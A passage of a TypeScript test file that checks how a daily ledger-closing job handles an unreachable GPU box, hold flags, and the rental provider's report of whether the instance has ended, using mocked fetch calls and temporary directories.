      experimentDir: join(dir, 'state', 'experiments'), outDir: join(dir, 'out'), rpcUrl: 'http://127.0.0.1:1', chainId: 31337,
      contract: null, siteUrl: 'https://example.test', gpu: null,
    };
  };
  const gone = async (): Promise<never> => {
    throw new Error('ssh: connect to host old.test port 22: No route to host');
  };
  try {
    // A box that answers but has nothing new: the reference bytes.
    const ref = cfgIn();
    await runDay(ref, { day, now, puller: async () => ({ ledger, hold: false }), receipt: false });
    const want = readFileSync(join(ref.outDir, `day-${dayDate(day)}.json`));
    // Unreachable but live, Texel not answering, or no TEXEL_KEY to ask with: the day waits.
    for (const boxLive of [async () => true, async () => { throw new Error('texel GET /instances: 0 fetch failed'); }, undefined]) {
      const cfg = cfgIn();
      await assert.rejects(runDay(cfg, { day, now, puller: gone, boxLive, receipt: false, alerts: { env: {} } }), /No route to host/);
      assert.equal(existsSync(cfg.outDir), false);
    }
    // Texel shows none live: the box's disk is gone, and the day closes from what the pulls kept.
    const cfg = cfgIn();
    const r = await runDay(cfg, { day, now, puller: gone, boxLive: async () => false, receipt: false, alerts: { env: {} } });
    assert.equal(r.held, false);
    const bytes = readFileSync(join(cfg.outDir, `day-${dayDate(day)}.json`));
    assert.ok(bytes.equals(want));
    assert.deepEqual(verifyDayLog(bytes).errors, []);
    assert.match(readFileSync(join(cfg.ledgerFile, '..', 'alerts.log'), 'utf8'), new RegExp(`day ${dayDate(day)}: day ${dayDate(day)} closed from the controller's copy of the ledger`));
    // A HOLD here still holds it.
    const h = cfgIn();
    writeFileSync(h.holdFile, '');
    assert.equal((await runDay(h, { day, now, puller: gone, boxLive: async () => false, receipt: false, alerts: { env: {} } })).held, true);
    assert.equal(existsSync(h.outDir), false);
    // So does a find on the boost box, and then nobody is told the day closed.
    const b = cfgIn();
    const boost = await runDay({ ...b, boostState: dirname(b.ledgerFile) }, { day, now, puller: gone, boxLive: async () => false, boostPuller: async () => ({ hold: true }), receipt: false, alerts: { env: {} } });
    assert.deepEqual([boost.held, existsSync(b.outDir), existsSync(join(dirname(b.ledgerFile), 'alerts.log'))], [true, false, false]);
    // A day closed with its box, run again by the hourly line once the box is gone: nothing to tell.
    const again = cfgIn();
    await runDay(again, { day, now, puller: async () => ({ ledger, hold: false }), receipt: false });
    assert.equal((await runDay(again, { day, now: now + 3600, puller: gone, boxLive: async () => false, receipt: false, alerts: { env: {} } })).held, false);
    assert.equal(existsSync(join(dirname(again.ledgerFile), 'alerts.log')), false);
  } finally {
    for (const d of dirs) rmSync(d, { recursive: true, force: true });
  }
});

test('day close: Texel is asked about the very instance the box came from; a pinned box or one brought up by hand waits', async (t) => {
  const day = 20_800;
  const ledger = [0, 1].map((s) => line(s, day * 86400 + 600 * (s + 1))).join('');
  const now = (day + 1) * 86400 + 3600;
  const w = newWallet();
  put(w, 1, 'running', 'rtx-5090');
  // The real client against the mock wallet, through a stubbed fetch: nothing leaves the machine.
  t.mock.method(globalThis, 'fetch', async (url: string, init?: RequestInit) => {
    const [status, v] = answer(w, init?.method ?? 'GET', new URL(url).pathname.replace('/api/v1', ''), String(init?.body ?? ''), '');
    return new Response(JSON.stringify(v), { status });
  });
  process.env.TEXEL_KEY = KEY;
  const dirs: string[] = [];
  const close = async (env: NodeJS.ProcessEnv, box?: Parameters<typeof setMainBox>[1]) => {
    const dir = mkdtempSync(join(tmpdir(), 'bombe-close-id-'));
    dirs.push(dir);
    const state = join(dir, 'state');
    mkdirSync(state, { recursive: true });
    writeFileSync(join(state, 'ledger.jsonl'), ledger);
    if (box) setMainBox(state, box);
    const cfg = { ...configFromEnv({ BOMBE_STATE_DIR: state, BOMBE_OUT_DIR: join(dir, 'out'), ...env }), boostState: undefined };
    const gone = async (): Promise<never> => {
      throw new Error('ssh: connect to host: No route to host');
    };
    try {
      await runDay(cfg, { day, now, puller: gone, receipt: false, alerts: { env: {} } });
    } catch (e) {
      return `threw: ${(e as Error).message}`;
    }
    return existsSync(join(state, 'alerts.log')) && existsSync(join(dir, 'out', `day-${dayDate(day)}.json`)) ? 'closed and told' : 'closed silently';
  };
  try {
    const fromRent = { instance: insId(1), gpu: 'rtx-5090', ...NEW_BOX };
    assert.match(await close({}, fromRent), /^threw: .*No route to host/);
    w.instances.get(insId(1))!.status = 'ended';
    assert.equal(await close({}, fromRent), 'closed and told');
    // The wallet runs nothing now, but these boxes are no instance Texel can vouch for.
    assert.match(await close({}, { instance: null, gpu: null, host: 'other.example', port: 2222, user: 'root' }), /^threw: .*No route to host/);
    assert.match(await close({ BOMBE_GPU_HOST: 'gpu.pinned.example' }), /^threw: .*No route to host/);
  } finally {
    delete process.env.TEXEL_KEY;
    for (const d of dirs) rmSync(d, { recursive: true, force: true });
  }
});
